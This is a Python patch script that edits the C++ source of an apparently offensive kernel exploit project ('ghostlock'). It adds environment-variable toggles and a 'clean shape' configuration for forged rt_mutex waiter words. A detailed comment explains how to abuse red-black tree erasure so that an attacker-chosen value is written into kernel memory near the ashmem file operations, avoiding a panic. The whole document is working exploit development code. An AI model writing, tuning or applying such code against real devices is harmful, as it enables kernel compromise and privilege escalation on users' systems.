p = r"ghostlock-app\src\core\route\select_stack_route.cpp"
s = open(p, encoding='utf-8', newline='').read()

# --- 1) GLK_SHIFT override -------------------------------------------------
old1 = """                   : kernel::PSELECT_WAITER_WORD_SHIFT;"""
new1 = """                   : kernel::PSELECT_WAITER_WORD_SHIFT;
        /* GLK_SHIFT overrides the tuned shift for one pass (see GLK_TWO_PASS). */"""
old1 = old1.replace(chr(10), chr(13)+chr(10)) if chr(13)+chr(10) in s else old1
assert old1 in s
s = s.replace(old1, new1, 1)

old2 = """    static int32_t pselect_waiter_shift(const select_stack::SelectStackRoute *context) {"""
new2 = """    static int32_t pselect_waiter_shift(const select_stack::SelectStackRoute *context) {
        if (const char *ov = std::getenv("GLK_SHIFT"); ov != nullptr) {
            return static_cast<int32_t>(std::atoi(ov));
        }"""
old2 = old2.replace(chr(10), chr(13)+chr(10)) if chr(13)+chr(10) in s else old2
assert old2 in s
s = s.replace(old2, new2, 1)

# --- 2) clean-shape values -------------------------------------------------
old3 = """            struct pselect_waiter_word words[] = {
                {2, (session::g_exploit_session.heap.current.fake_right), "tree_pc"},
                {3, 0, "tree_right"},
                {4, request->target, "tree_left"},
                {5, (session::g_exploit_session.heap.current.fake_right), "pi_pc"},
                {6, 0, "pi_right"},
                {7, request->target, "pi_left"},
                {8, (session::g_exploit_session.heap.current.fake_task), "task"},
                {9, (session::g_exploit_session.heap.current.fake_lock), "lock"},
                {10, (static_cast<uint64_t>(kernel::FAKE_WAITER_PRIO) << 32) | 3, "wake_prio"},
                {11, 0, "deadline"},
                {12, 0, "ww_ctx"},
            };"""
new3 = """            /* GLK_CLEAN: the only panic-free erase shape derived from
             * __rb_erase_augmented(): rb_left == 0 selects the !tmp arm, and with
             * pc == 1 __rb_parent(pc) is NULL, so __rb_change_child() stores the
             * child into root->rb_node and rebalance stays NULL (no
             * __rb_erase_color, which would dereference a NULL sibling).  The
             * root lives at lock + 8, so the planted value R lands at T == lock+8;
             * R itself must have zero children because the follow-up
             * rt_mutex_enqueue() walks into it. */
            const bool clean = std::getenv("GLK_CLEAN") != nullptr;
            const auto clean_alias = [](uint64_t image_off) {
                return static_cast<uint64_t>(
                        session::g_exploit_session.addresses.data_alias(
                                ::ghostlock::target::address::kImageTextBase + image_off));
            };
            const uint64_t clean_lock =
                    std::getenv("GLK_LOCK_ZERO") != nullptr
                        ? clean_alias(0x03d2e808ULL)
                        : clean_alias(static_cast<uint64_t>(
                                              ::ghostlock::kernel::ASHMEM_MISC_FOPS_OFF) - 8ULL);
            const uint64_t clean_value =
                    std::getenv("GLK_CLEAN_POISON") != nullptr
                        ? 0xdead000000001000ULL
                    : std::getenv("GLK_CLEAN_ZEROVAL") != nullptr
                        ? clean_alias(0x03d2e908ULL)
                        : static_cast<uint64_t>(
                                  session::g_exploit_session.heap.current.fake_fops);
            struct pselect_waiter_word words[] = {
                {2, clean ? 1ULL
                          : (session::g_exploit_session.heap.current.fake_right), "tree_pc"},
                {3, clean ? clean_value : 0ULL, "tree_right"},
                {4, clean ? 0ULL : request->target, "tree_left"},
                {5, clean ? 0ULL
                          : (session::g_exploit_session.heap.current.fake_right), "pi_pc"},
                {6, 0, "pi_right"},
                {7, clean ? 0ULL : request->target, "pi_left"},
                {8, (session::g_exploit_session.heap.current.fake_task), "task"},
                {9, clean ? clean_lock
                          : (session::g_exploit_session.heap.current.fake_lock), "lock"},
                {10, clean ? 0ULL
                           : ((static_cast<uint64_t>(kernel::FAKE_WAITER_PRIO) << 32) | 3),
                 "wake_prio"},
                {11, clean ? 139ULL : 0ULL, "deadline"},
                {12, 0, "ww_ctx"},
            };"""
old3 = old3.replace(chr(10), chr(13)+chr(10)) if chr(13)+chr(10) in s else old3
assert old3 in s
s = s.replace(old3, new3, 1)

open(p, 'w', encoding='utf-8', newline='').write(s)
print("clean shape + GLK_SHIFT applied on top of HEAD")
